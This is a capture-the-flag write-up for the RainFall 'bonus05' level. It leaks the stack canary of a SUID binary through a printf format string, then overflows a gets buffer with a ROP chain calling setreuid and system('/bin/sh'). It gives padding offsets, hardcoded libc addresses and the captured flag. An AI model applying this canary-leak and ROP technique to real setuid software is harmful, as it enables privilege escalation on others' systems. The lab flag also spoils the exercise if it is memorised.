# RainFall bonus05 — `environ` (format-string canary leak + gets ROP) · final level

- **Goal**: Exploit the SUID binary `/home/bonus05/environ` (SUID flagbonus05, uid 1032) to get a shell and read `/home/flagbonus05/.pass`.
- **Flag**: `nvazef2rudbey6zmn8pe6kqzpjufcigw`
- **Vulnerability**: format string in `trace_query` (canary leak) + `gets` overflow in `handle_input` — **different functions**.
- **Technique**: re-insert the canary leaked in (A) into the (B) overflow → ROP (`setreuid`+`system`).
- **Significance**: the final binary of the whole RainFall journey.

---

## 1. Protections

| Protection | State | Impact |
| --- | --- | --- |
| Stack Canary | **Present** | must leak before the overflow |
| NX | Enabled | ROP |
| PIE | Enabled | fixed since ASLR off (`0x555555554000`) |
| Full RELRO | Enabled | GOT not writable → stack ROP |
| ASLR | Disabled (`=0`) | libc fixed → leak **only the canary** |

> Every mitigation is on, but with ASLR off the real barrier is **just the stack canary**.

---

## 2. Structure & Vulnerability (two bugs in different functions)

```c
// main: init_vault(); print_banner(); trace_query(); handle_input();

// (A) trace_query — format string (runs first)
fgets(buf, 0x40, stdin);  printf("Resolving "); printf(buf);   // <-- format!

// (B) handle_input — gets overflow
info_leak();              // prints environ@, vault@ (unused since ASLR off)
gets(rbp-0x60);           // <-- unbounded, canary present
```

**The link**: the canary is process-global (TLS) → re-inserting the value leaked in (A) into (B) passes `__stack_chk_fail`.

---

## 3. Exploit — leak (A) → overflow (B)

**Canary position `%15$p`**: in `trace_query`, `sub rsp,0x50`, canary `rbp-0x8=rsp+0x48`, `%N$p=[rsp+(N-6)*8]` → `(N-6)*8=0x48` → **N=15**.
```
1) trace_query fgets  ->  "%13$p.%14$p.%15$p.%16$p.%17$p"  (29B, within fgets 0x40 limit)
     printf -> leak canary (%15$p, low byte 00)   # environ@(0x7f..)·vault@(0x55..) filtered by prefix
2) handle_input gets  ->  overflow payload
```

**Overflow payload** (buf `rbp-0x60`, canary `rbp-0x8` → **0x58 = 88**):
```
[0x00] "A"*0x58       # buf ~ just before canary
[0x58] p64(canary)    # re-insert leaked canary
[0x60] "B"*8          # saved rbp
[0x68] ROP            # from the return address
```
First 4B non-command (`"AAAA"`) → `puts` → `handle_input` returns → ROP.

**ROP** (`main` has no `setreuid`):
```
setreuid(1032,1032)  ;  pop rdi; &"/bin/sh"  ;  system      (0 alignment rets here)
```
Addresses **hardcoded** (ASLR off): `pop rdi`=`0x7ffff7d0f84b`, `pop rsi`=`0x7ffff7d10b3d`, `setreuid`=`0x7ffff7d27330`, `system`=`0x7ffff7c58750`, `/bin/sh`=`0x7ffff7dcc42f`. Delivery: pwntools + SSH, `recvuntil` on `Trace tag:`/`Resolving`/`Query:`. Alignment is hardcoded 0. If the random canary has a `0x0a`, that run fails → `run_all.sh` retries.

---

## 4. Attack chain & result

```
trace_query  : fgets "%15$p" -> printf leak -> canary
handle_input : gets "A"*88 + canary + "B"*8 + ROP  (first 4B non-command -> puts -> return)
return -> setreuid(1032,1032); system("/bin/sh")
  -> cat /home/flagbonus05/.pass
```
```
canary = 0x83ada2aef5540700
uid=1032(flagbonus05) gid=1017(bonus05) ...
nvazef2rudbey6zmn8pe6kqzpjufcigw
```

---

## 5. Likely Q&A

- **How are the two bugs linked?** → The canary is process-global → leak in `trace_query`, re-insert in `handle_input`.
- **What to leak?** → Just the canary (ASLR off → `info_leak`'s environ·vault are unneeded).
- **Format-length caution?** → Keep 5 `%p` (29B) within the `fgets(0x40)` limit — overshoot leaves leftovers that contaminate the next input (level10 lesson).
- **Everything mitigated?** → Even with Full RELRO + canary + PIE, one disabled ASLR lets "canary leak + gets ROP" through.

## References
- nm: https://man7.org/linux/man-pages/man1/nm.1.html
- format string / ret2libc: https://ir0nstone.gitbook.io/notes/binexp
- stack leak via `__environ`: https://ir0nstone.gitbook.io/notes/binexp/stack/aslr/bypassing-aslr-with-an-information-leak

> **Fact-check**: canary (`%15$p`), padding (88), libc offsets, flagbonus05 uid (1032) — measured on this machine (ASLR off, glibc 2.39).
